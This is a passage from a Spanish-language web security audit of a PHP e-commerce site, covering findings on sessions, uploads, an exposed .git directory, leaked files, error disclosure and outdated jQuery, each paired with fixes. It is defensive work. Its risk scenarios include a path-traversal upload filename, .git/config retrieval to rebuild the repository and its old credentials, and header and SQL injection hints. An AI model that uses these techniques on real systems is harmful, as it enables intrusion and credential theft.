| **Escenario de riesgo** | Subida repetida de imágenes hasta agotar la cuota del hosting; o `name="../../index.php.jpg"` para escribir fuera del directorio previsto (según el saneado del servidor). |
| **Recomendación** | Exigir sesión administrativa y CSRF; verificar MIME real con `finfo`; validar dimensiones y tamaño (≤ 5 MB); generar el nombre en el servidor; re-codificar con GD cuando esté disponible; mantener la lista blanca de extensiones. |
| **Archivos a modificar** | Los 4 manejadores; `lib/upload.php`; formularios de alta y edición de producto |
| **Prueba de corrección** | `POST` anónimo → 401 · nombre con `../` rechazado · archivo `.php` renombrado rechazado por MIME · archivo de 20 MB rechazado |
| **Riesgo de regresión** | Medio: la subida debe seguir funcionando desde el panel |
| **Tarea** | T-031 |

## SEC-021 — Sesiones sin endurecer

| Campo | Contenido |
|---|---|
| **Categoría** | Gestión de sesiones |
| **Archivo y líneas** | `login.php:2-4` y `:67` (regeneración **comentada**); `cuenta.php:3`, `:84`; `salir.php:10-14`; 43 archivos con `session_start()` |
| **Evidencia** | 0 usos de `session_set_cookie_params`, `HttpOnly`, `SameSite`, `session.use_strict_mode`; cierre por `unset` sin `session_destroy()`; contraseña almacenada en la sesión. |
| **Estado** | **Probable** (los flags pueden estar activos en `php.ini`; no verificable sin el servidor) |
| **Severidad** | Media |
| **Impacto** | Si el `php.ini` no los activa: cookie accesible desde JavaScript (cualquier XSS se convierte en robo de sesión) y susceptible de fijación; persistencia del acceso tras el cierre. |
| **Escenario de riesgo** | Con SEC-015 explotado y la cookie sin `HttpOnly`, el atacante reutiliza la sesión del administrador sin necesitar su contraseña. |
| **Recomendación** | `session_set_cookie_params(['httponly'=>true,'secure'=>true,'samesite'=>'Lax'])` antes de `session_start()`; `session_regenerate_id(true)` al autenticar; `session_destroy()` al salir; `session.use_strict_mode=1`. |
| **Archivos a modificar** | Los 43 archivos con `session_start()`; nuevo `lib/session.php` |
| **Prueba de corrección** | La cookie presenta `HttpOnly`, `Secure` y `SameSite` · el identificador cambia tras el login · la sesión es inválida tras el cierre |
| **Riesgo de regresión** | Bajo (el flag `secure` requiere HTTPS, ya forzado en `.htaccess:37-38`) |
| **Tarea** | T-027 |

## SEC-022 — Directorio `.git` dentro del webroot

| Campo | Contenido |
|---|---|
| **Categoría** | Exposición de archivos |
| **Archivo y líneas** | `.git/` (raíz del sitio, ~1 115 MB); `.htaccess` (42 líneas) sin regla de bloqueo |
| **Evidencia** | El directorio existe en el *document root* y no hay `<DirectoryMatch>`, `RedirectMatch` ni `RewriteRule` que lo excluya. |
| **Estado** | **Probable** (el acceso depende de la configuración de Apache; el servidor local estaba detenido) |
| **Severidad** | Alta |
| **Impacto** | Exposición del código fuente y del historial completo, **incluidos los secretos históricos** aunque se purgue el remoto. |
| **Escenario de riesgo** | `GET /.git/config` revela el remoto; con herramientas públicas se reconstruyen los objetos y se obtiene el código y las credenciales de commits antiguos. |
| **Recomendación** | Desplegar solo el contenido (sin `.git`) y añadir denegación explícita: `RedirectMatch 404 /\.git` y bloqueo de archivos que empiezan por punto. |
| **Archivos a modificar** | `.htaccess`; procedimiento de despliegue |
| **Prueba de corrección** | `curl https://<sitio>/.git/config` → 404/403 |
| **Riesgo de regresión** | Nulo |
| **Tarea** | T-004, T-026 |

## SEC-023 — Documentación interna y datos comerciales servidos públicamente

| Campo | Contenido |
|---|---|
| **Categoría** | Exposición de información |
| **Archivo y líneas** | `README.md`, `CHANGELOG.md`, `implementation_plan.md`, `implementation_plan_fase1.md`, `implementation_plan_v2.md`, `pasos.txt`, `Documento_Ejecutivo_Modernizacion_Fonarte_Latino.docx`, `Analisis Belive.xlsx`, `Analisis Orchard.xlsx`, `Comparativa Belive VS Orchard.xlsx`, `Actividades Allan.xlsx`, `Tablas Youtube.xlsx`, `Videos (1).xlsx`, `Copia de Videos (1).xlsx`, `etiquetas videos Orchard` |
| **Evidencia** | Todos están en la raíz servida; el `.htaccess` no bloquea `.md`, `.txt`, `.xlsx` ni `.docx`. Varios están rastreados por Git. |
| **Estado** | Confirmado |
| **Severidad** | Media |
| **Impacto** | `CHANGELOG.md` e `implementation_plan.md` enumeran las vulnerabilidades del sitio y su arquitectura interna: es un mapa del ataque servido públicamente, además de exposición comercial. |
| **Escenario de riesgo** | Un atacante descarga `implementation_plan.md` y conoce de antemano el estado de seguridad, los archivos y las debilidades pendientes. |
| **Recomendación** | Retirar del *webroot*; mantener en repositorio privado; bloquear por extensión en `.htaccess`. |
| **Archivos a modificar** | Los archivos listados (mover); `.htaccess` |
| **Prueba de corrección** | `curl` a cada ruta → 403/404 |
| **Riesgo de regresión** | Nulo |
| **Tarea** | T-004 |

## SEC-024 — Mensajes de error de base de datos expuestos

| Campo | Contenido |
|---|---|
| **Categoría** | Manejo de errores / exposición de información |
| **Archivo y líneas** | 267 ocurrencias de `or die(mysqli_error($conexion))`; ejemplos `catalogo.php:47`, `ajax_contenido_borra_prod.php:95`, `pago.php:115` |
| **Evidencia** | El mensaje del motor se imprime en la respuesta HTTP; **0** usos de `error_log` en todo el árbol. |
| **Estado** | Confirmado |
| **Severidad** | Media |
| **Impacto** | Facilita la explotación de SEC-012 (nombres de tabla, columnas y fragmentos de consulta) y priva al equipo de información operativa. |
| **Escenario de riesgo** | Provocar un error con una comilla revela la consulta y el nombre de la tabla, permitiendo construir una inyección UNION precisa. |
| **Recomendación** | `display_errors=Off`, `log_errors=On` con ruta fuera del webroot; sustituir los `die()` por una función que registre y devuelva una página genérica; manejador global de excepciones. |
| **Archivos a modificar** | Los 267 puntos; `Connections/conexion.php`; configuración del hosting |
| **Prueba de corrección** | Provocar un error de BD: el usuario ve un mensaje genérico y el detalle aparece solo en el registro |
| **Riesgo de regresión** | Bajo |
| **Tarea** | T-005, T-023 |

## SEC-025 — Dependencias front-end obsoletas

| Campo | Contenido |
|---|---|
| **Categoría** | Dependencias vulnerables |
| **Archivo y líneas** | `js/jquery.js` (1.11.1); `jquery.js` raíz (1.6.4); `login.php:139` (CDN 1.12.0) y `:233` (local 1.11.1); `css/bootstrap.min.css` (3.3.6); `font-awesome/` (4.x); `js/jqBootstrapValidation.js`; `tablas_dinamicas/jquery.min.js` (2.1.3) |
| **Evidencia** | Firmas de versión en las cabeceras de cada archivo. Sin `composer.json` ni `package.json` en la aplicación: no hay gestor que las actualice. |
| **Estado** | Confirmado |
| **Severidad** | Media |
| **Impacto** | Las versiones de jQuery anteriores a 3.5.0 presentan XSS en `.html()`, `$.ajax` y `parseHTML`; anteriores a 3.4.0, *prototype pollution* en `$.extend`. Bootstrap 3 no recibe parches. |
| **Escenario de riesgo** | Un XSS reflejado (SEC-014) se amplifica con la versión vulnerable de jQuery al transformar el HTML recibido. |
| **Recomendación** | Unificar en jQuery 3.7.x local con `defer`; planificar Bootstrap 5; fijar versiones; introducir gestor para poder auditar. |
| **Archivos a modificar** | `js/jquery.js`, `jquery.js`, `login.php`, todas las páginas que cargan jQuery |
| **Prueba de corrección** | Una sola etiqueta `script` de jQuery por página · `$.fn.jquery` coherente · 0 vulnerabilidades altas en auditoría de dependencias |
| **Riesgo de regresión** | Medio (`.load()`, `.size()`, `.andSelf()` en plantillas) |
| **Tarea** | T-042 |

## SEC-026 — Formularios de contacto con `mail()` y cabeceras derivadas de entrada

| Campo | Contenido |
|---|---|
| **Categoría** | Inyección de cabeceras / código sin uso |
| **Archivo y líneas** | `mail/contact.php:19`; `bin/contact_me.php:18-23`; `js/contact_me.js` |
| **Evidencia** | `$headers .= "Reply-To: $email_address"` con el valor de `$_POST`; el destinatario es fijo (`your-email@your-domain.com`, valor de plantilla nunca sustituido). No se encontró ningún formulario público que invoque estos archivos. |
| **Estado** | Confirmado |
| **Severidad** | Baja |
| **Impacto** | Correo malformado o envío a través del servidor; código de plantilla sin mantenimiento. |
| **Escenario de riesgo** | Inyección de un salto de línea en `Reply-To` para añadir cabeceras (parcialmente mitigado por `FILTER_VALIDATE_EMAIL`). |
| **Recomendación** | Eliminar ambos archivos si no se usan (no se encontraron referencias públicas); si se conservan, migrar a PHPMailer 6 con validación. |
| **Archivos a modificar** | `mail/contact.php`, `bin/contact_me.php`, `js/contact_me.js` |
| **Prueba de corrección** | 0 referencias desde el HTML público · `mail()` no se usa en el árbol |
| **Riesgo de regresión** | Nulo |
| **Tarea** | T-004 |

## SEC-027 — Contraseña almacenada en la sesión

| Campo | Contenido |
|---|---|
| **Categoría** | Exposición de datos |
| **Archivo y líneas** | `cuenta.php:84` (`$_SESSION['USUARIO_ECOMMERCE'] = $row_LoginRS;` — fila completa con `psw`); `login.php:72` (`$_SESSION['USUARIO']`) |
| **Evidencia** | La fila se asigna íntegra; el resto del código usa `['id']`, `['nombre']`, `['email']`, pero la contraseña permanece en el almacén de sesión. |
| **Estado** | Confirmado |
| **Severidad** | Baja |
| **Impacto** | Un volcado del directorio de sesiones, un `var_dump` accidental o un `print_r` puede exponer la contraseña en claro (agravado por SEC-008). |
| **Escenario de riesgo** | Depuración activada o copia del directorio de sesiones: la contraseña del usuario queda legible sin necesidad de atacar la base. |
| **Recomendación** | Seleccionar solo las columnas necesarias (`id`, `nombre`, `email`) y nunca la contraseña; retirar `print_r` de la vista. |
| **Archivos a modificar** | `cuenta.php`, `login.php`, `mi_perfil.php` |
| **Prueba de corrección** | `var_dump($_SESSION)` no contiene la clave `psw` |
| **Riesgo de regresión** | Bajo |
| **Tarea** | T-027 |

## SEC-028 — Archivos de depuración y andamiaje servidos

| Campo | Contenido |
|---|---|
| **Categoría** | Exposición de información / superficie de ataque |
| **Archivo y líneas** | `p.php` (`:6-19`, imprime variables y un `count()` de una cadena), `pruebas.php`, `sdss.php`, `blank.php`, `blank_2.php`, `version.php`, `prueba.php`, `email_prueba.php`, `valida_psw.php`, `funciones.js`, `js/prueba.js`, `js/index.php` |
| **Evidencia** | Son archivos de prueba y restos de desarrollo servidos por el *webroot*; algunos exponen salida de depuración y otros duplican la guarda de administración sin función real. |
| **Estado** | Confirmado |
| **Severidad** | Media |
| **Impacto** | Superficie de ataque adicional y ruido que dificulta distinguir el código en uso; `js/index.php` es JavaScript con extensión `.php` y `funciones.js` no es JavaScript válido. |
| **Escenario de riesgo** | Un escáner enumera archivos y encuentra rutas de prueba que no reciben mantenimiento ni correcciones, usándolas para fingerprinting o para acceder a lógica duplicada. |
| **Recomendación** | Retirar del despliegue (conservando el historial en Git) y añadir bloqueo por patrón en `.htaccess`. |
| **Archivos a modificar** | Los archivos listados (eliminar del despliegue) |
| **Prueba de corrección** | Cada ruta → 404 |
| **Riesgo de regresión** | Nulo (no se encontraron referencias desde páginas en uso) |
| **Tarea** | T-004 |

## SEC-029 — Divulgación de trazas por el cambio de modo de error de `mysqli` en PHP 8.1

| Campo | Contenido |
|---|---|
| **Categoría** | Manejo de errores / configuración |
| **Archivo y líneas** | `Connections/conexion.php:12` (conexión, sin `mysqli_report`); 267 `or die(mysqli_error())` que **dejarán de ejecutarse**; cualquier archivo con consultas |
| **Evidencia** | El manual oficial de cambios incompatibles de PHP 8.1 documenta: «The default error handling mode has been changed from "silent" to "exceptions"». En este código no hay **ningún** `mysqli_report` ni bloque `try/catch` (0 en todo el árbol), por lo que toda consulta fallida lanzará `mysqli_sql_exception` no capturada. |
| **Estado** | **Probable** (el cambio de comportamiento es seguro; la divulgación depende de que `display_errors` esté activo en el servidor) |
| **Severidad** | Media |
| **Impacto** | Con `display_errors=On`: traza completa con rutas absolutas, líneas y SQL en la respuesta HTTP. Con `display_errors=Off`: página en blanco (500), sin información para el usuario ni para el equipo (0 registros, SEC-024). |
| **Escenario de riesgo** | Cualquier error provocable (parámetro inválido, cupón inexistente, tabla bloqueada) devuelve al visitante la ruta física del servidor y el fragmento de consulta, útil para preparar una inyección. |
| **Recomendación** | `display_errors=Off` y `log_errors=On` (T-005) **antes** del cambio de runtime; manejador global de excepciones que registre con contexto y muestre una página de error genérica; sustituir los 267 `die()` por manejo controlado. |
| **Archivos a modificar** | `Connections/conexion.php`; nuevo `lib/error.php`; los 267 puntos |
| **Prueba de corrección** | Provocar un fallo de consulta: respuesta genérica, sin rutas ni SQL, y entrada correspondiente en el registro |
| **Riesgo de regresión** | Bajo; `mysqli_report(MYSQLI_REPORT_OFF)` revierte el comportamiento como medida de emergencia (no como estado final) |
| **Tarea** | T-005, T-023 |

---

## Trazabilidad: hallazgo → tarea

| Tarea | Hallazgos cubiertos |
|---|---|
| T-001 | SEC-001, SEC-002, SEC-003, SEC-004 |
| T-004 | SEC-005, SEC-022, SEC-023, SEC-026, SEC-028 |
| T-005 | SEC-024, SEC-029 |
| T-007 | SEC-006, SEC-007 |
| T-008 | SEC-017 |
| T-009 | SEC-009, SEC-010, SEC-011, SEC-013 |
| T-023 | SEC-024, SEC-029 |
| T-026 | SEC-002, SEC-003, SEC-004, SEC-022, SEC-023 |
| T-027 | SEC-021, SEC-027 |
| T-028 | SEC-008 |
| T-029 | SEC-012, SEC-019 |
| T-030 | SEC-014, SEC-015, SEC-016 |
| T-031 | SEC-020 |
| T-032 | SEC-018 |
| T-042 | SEC-025 |

**Cobertura: 29/29 hallazgos con al menos una tarea asignada.** Ningún hallazgo queda sin acción ni
sin justificación documentada.
